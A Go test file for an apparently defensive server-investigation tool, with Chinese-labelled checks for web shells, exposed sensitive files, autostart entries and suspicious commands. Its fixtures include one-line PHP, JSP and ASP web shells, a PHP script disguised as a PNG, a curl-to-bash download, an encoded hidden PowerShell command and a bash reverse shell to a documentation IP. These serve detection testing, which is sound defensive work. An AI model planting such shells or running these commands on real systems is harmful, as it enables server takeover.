package investigate

import (
	"os"
	"path/filepath"
	"slices"
	"testing"
	"time"
)

func TestInspectFile(t *testing.T) {
	site, _ := filepath.EvalSymlinks(t.TempDir())
	os.Mkdir(filepath.Join(site, "uploads"), 0o755)
	inspect := func(name, content string) File {
		t.Helper()
		path := filepath.Join(site, name)
		if err := os.WriteFile(path, []byte(content), 0o644); err != nil {
			t.Fatal(err)
		}
		s, err := InspectFile(t.Context(), []string{site}, path)
		if err != nil {
			t.Fatal(err)
		}
		return s
	}
	for content, want := range map[string]string{
		`<?php system($_GET["c"]);`:                                   "直接执行请求中的内容",
		`<?php $_GET["f"]($_GET["a"]);`:                               "把请求中的内容当作函数调用",
		`<?php eval(base64_decode("x"));`:                             "执行解码后的内容",
		`<% Runtime.getRuntime().exec(request.getParameter("c")); %>`: "JSP 执行请求中的命令",
		`<%eval request("c")%>`:                                       "ASP 执行请求中的内容",
	} {
		if s := inspect("a.php", content); !slices.Contains(s.Signs, want) {
			t.Errorf("%s: got %v, want %s", content, s.Signs, want)
		}
	}
	s := inspect("uploads/logo.png", "\x89PNG <?php echo 1;")
	if !s.InUpload || !slices.Contains(s.Signs, "伪装成图片的 PHP 脚本") {
		t.Errorf("got %+v", s)
	}
	if time.Since(s.CreatedAt) > time.Minute {
		t.Errorf("出现时间有误：%v", s.CreatedAt)
	}
	for _, content := range []string{`<?php $id = intval($_GET["id"]); echo $id;`, `<?php $data = base64_decode($row["image"]);`, `<?php $this->execute($sql);`} {
		if s := inspect("b.php", content); len(s.Signs) > 0 {
			t.Errorf("%s 被误判为 %v", content, s.Signs)
		}
	}
}

func TestListDir(t *testing.T) {
	dir := t.TempDir()
	os.Mkdir(filepath.Join(dir, "sub"), 0o755)
	os.WriteFile(filepath.Join(dir, "sub", "hidden"), nil, 0o644)
	os.WriteFile(filepath.Join(dir, "a.exe"), []byte("MZ"), 0o644)
	list, more, err := ListDir(dir)
	if err != nil || more || len(list) != 2 {
		t.Fatalf("%+v，%v，%v", list, more, err)
	}
	for _, e := range list {
		if e.Dir != (e.Name == "sub") || time.Since(e.appeared()) > time.Minute {
			t.Errorf("got %+v", e)
		}
	}
	if list, _, err := ListDir(filepath.Join(dir, "none")); err == nil {
		t.Errorf("不存在的目录应当报错：%v", list)
	}
	if list, _, err := ListDir(t.TempDir()); err != nil || len(list) != 0 {
		t.Errorf("空目录：%v，%v", list, err)
	}
}

func TestAutostartRuns(t *testing.T) {
	const path = `C:\x log\a.exe`
	for command, want := range map[string]bool{
		`cmd /c start "" "C:\x log\a.exe"`: true, `C:\X LOG\A.EXE -s`: true,
		`C:\x log\a.exe.bak`: false, `D:\C:\x log\a.exe`: false, `C:\x log\b.exe`: false,
	} {
		if got := (Autostart{Command: command}).Runs(path); got != want {
			t.Errorf("%s: got %v", command, got)
		}
	}
}

func TestSensitiveFiles(t *testing.T) {
	site := t.TempDir()
	os.MkdirAll(filepath.Join(site, ".git", "objects"), 0o755)
	for _, name := range []string{".env", "backup.sql.gz", "index.php", "app.js", "site.key"} {
		os.WriteFile(filepath.Join(site, name), nil, 0o644)
	}
	list, err := SensitiveFiles(t.Context(), []string{site}, 100)
	if err != nil {
		t.Fatal(err)
	}
	var names []string
	for _, f := range list {
		names = append(names, filepath.Base(f.Path))
	}
	slices.Sort(names)
	if !slices.Equal(names, []string{".env", ".git", "backup.sql.gz", "site.key"}) {
		t.Errorf("got %v", names)
	}
	if list, _ := SensitiveFiles(t.Context(), []string{site}, 2); len(list) != 2 {
		t.Errorf("没有遵守上限：%v", list)
	}
}

func TestCommandSigns(t *testing.T) {
	for command, want := range map[string]string{
		"curl -fsSL http://203.0.113.9/a.sh | bash":                  "下载后直接执行",
		"powershell -w hidden -enc SQBFAFgAKABOAGUAdwAtAE8AYgBqAA==": "执行编码后的命令",
		"bash -i >& /dev/tcp/203.0.113.9/4444 0>&1":                  "反弹命令行",
		"/tmp/.x/kdevtmpfsi":                                         "从临时目录运行",
		`C:\Users\Public\a.exe`:                                      "从临时目录运行",
	} {
		if got := CommandSigns(command); !slices.Contains(got, want) {
			t.Errorf("%s: got %v, want %s", command, got, want)
		}
	}
	for _, command := range []string{
		"/www/server/cron/abc >> /www/server/cron/abc.log 2>&1", "certbot renew --quiet", "find /tmp -mtime +7 -delete",
		`"C:\Program Files\MySQL\bin\mysqld.exe" --defaults-file=my.ini`, "curl -s http://localhost/cron.php > /dev/null",
	} {
		if got := CommandSigns(command); len(got) > 0 {
			t.Errorf("%s 被误判为 %v", command, got)
		}
	}
}
